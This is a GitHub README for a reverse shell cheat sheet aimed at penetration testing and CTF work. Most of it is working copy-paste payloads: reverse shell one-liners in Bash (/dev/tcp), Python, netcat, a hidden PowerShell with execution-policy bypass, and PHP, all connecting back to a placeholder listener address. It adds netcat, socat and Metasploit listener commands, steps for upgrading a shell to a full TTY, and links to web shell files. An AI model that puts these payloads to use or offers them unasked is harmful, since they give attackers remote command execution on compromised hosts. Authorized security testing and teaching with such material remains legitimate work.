<p align="center">
  <img src="https://github.com/Mr-Whiskerss/Reverse_Shells/blob/main/banner.png" alt="Reverse Shells Banner" width="800"/>
</p>

# 🐚 Reverse Shells Cheat Sheet

A curated collection of reverse shell one-liners and payloads for penetration testing, CTF challenges, and security engagements. Quick copy-paste reference when you need to pop a shell fast.

## 📖 Overview

This repository contains ready-to-use reverse shell commands across multiple languages and platforms. Each shell is documented in its own markdown file with usage notes and variations.

**⚠️ For authorized security testing only.**

## 🗂️ Available Shells

| Shell | File | Platform | Notes |
|-------|------|----------|-------|
| **Bash** | [Bash Reverse Shell.md](Bash%20Reverse%20Shell.md) | Linux/Unix | Most common, works on most *nix systems |
| **Netcat** | [Netcat Reverse Shell.md](Netcat%20Reverse%20Shell.md) | Linux/Unix/Windows | Traditional `-e` and FIFO variations |
| **Python** | [Python Reverse Shell.md](Python%20Reverse%20Shell.md) | Cross-platform | Python 2 & 3 compatible |
| **PHP** | [PHP Reverse Shells.md](PHP%20Reverse%20Shells.md) | Web servers | Great for web app exploitation |
| **PowerShell** | [Powershell Reverse Shell.md](Powershell%20Reverse%20Shell.md) | Windows | Native Windows, multiple methods |
| **Perl** | [Perl Reverse Shell.md](Perl%20Reverse%20Shell.md) | Cross-platform | Often pre-installed on older systems |
| **Ruby** | [Ruby Reverse Shell.md](Ruby%20Reverse%20Shell.md) | Cross-platform | Clean socket implementation |
| **Node.js** | [Node.js Reverse Shell.md](Node.js%20Reverse%20Shell.md) | Cross-platform | For Node environments |
| **Golang** | [Goland Reverse Shell.md](Goland%20Reverse%20Shell.md) | Cross-platform | Compiled binary option |
| **JSP** | [JSP Reverse Shell.md](JSP%20Reverse%20Shell.md) | Java web servers | Tomcat, JBoss, etc. |
| **ASP** | [ASP Reverse Shell.md](ASP%20Reverse%20Shell.md) | Windows/IIS | Classic ASP |
| **ASPX** | [Shell.aspx](Shell.aspx) | Windows/IIS | .NET web shell |
| **WAR** | [WAR Reverse Shell.md](WAR%20Reverse%20Shell.md) | Java app servers | Deployable package |
| **Telnet** | [Telnet Reverse Shell.md](Telnet%20Reverse%20Shell.md) | Linux/Unix | When netcat isn't available |
| **Curl** | [Curl_Reverse_Shell.md](Curl_Reverse_Shell.md) | Linux/Unix | HTTP-based shell delivery |

## 🎧 Setting Up Your Listener

Before executing any reverse shell, start a listener on your attack machine:

```bash
# Basic Netcat listener
nc -lvnp 4444

# Netcat with readline support (better shell)
rlwrap nc -lvnp 4444

# Ncat with SSL (encrypted)
ncat --ssl -lvnp 4444

# Socat listener
socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash

# Metasploit multi/handler
msfconsole -q -x "use exploit/multi/handler; set payload generic/shell_reverse_tcp; set LHOST 0.0.0.0; set LPORT 4444; run"
```

See [Netcat listener.md](Netcat%20listener.md) for more listener options.

## 🚀 Quick Start Examples

**Replace `$IP` with your listener IP and `$PORT` with your listener port.**

### Bash
```bash
bash -i >& /dev/tcp/$IP/$PORT 0>&1
```

### Python
```python
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("$IP",$PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

### Netcat (with -e)
```bash
nc -e /bin/sh $IP $PORT
```

### PowerShell
```powershell
powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("$IP",$PORT);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

### PHP
```php
php -r '$sock=fsockopen("$IP",$PORT);exec("/bin/sh -i <&3 >&3 2>&3");'
```

## 🔧 Upgrading Your Shell

Once you have a basic shell, upgrade it to a fully interactive TTY:

```bash
# Step 1: Spawn a PTY
python -c 'import pty; pty.spawn("/bin/bash")'
# or
python3 -c 'import pty; pty.spawn("/bin/bash")'
# or
script -qc /bin/bash /dev/null

# Step 2: Background the shell
Ctrl+Z

# Step 3: Configure your terminal
stty raw -echo; fg

# Step 4: Set terminal type
export TERM=xterm-256color
export SHELL=bash

# Step 5: Fix terminal size (optional)
stty rows 40 cols 160
```

## 📚 Resources & Credits

This collection was compiled from various sources across the security community:

- [HighOn.Coffee - Reverse Shell Cheat Sheet](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [Qazeer's Security Notes](https://notes.qazeer.io/)
- [PentestMonkey](https://pentestmonkey.net/)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [RevShells.com](https://www.revshells.com/)

## 🔗 Related Tools

| Tool | Description |
|------|-------------|
| [revshells.com](https://www.revshells.com/) | Online reverse shell generator |
| [msfvenom](https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-msfvenom.html) | Metasploit payload generator |
| [pwncat](https://github.com/calebstewart/pwncat) | Fancy reverse shell handler |
| [rlwrap](https://github.com/hanslub42/rlwrap) | Readline wrapper for better shells |

## ⚠️ Disclaimer

This repository is intended for **authorized security testing and educational purposes only**. 

Always obtain proper written authorization before testing systems you do not own. Unauthorized access to computer systems is illegal and punishable by law.

The author assumes no liability for misuse of this information.

## 📜 License

This project is licensed under the [GNU GPL-3.0 License](LICENSE).

---

<p align="center">
  <b>⭐ Star this repo if you find it useful!</b>
</p>
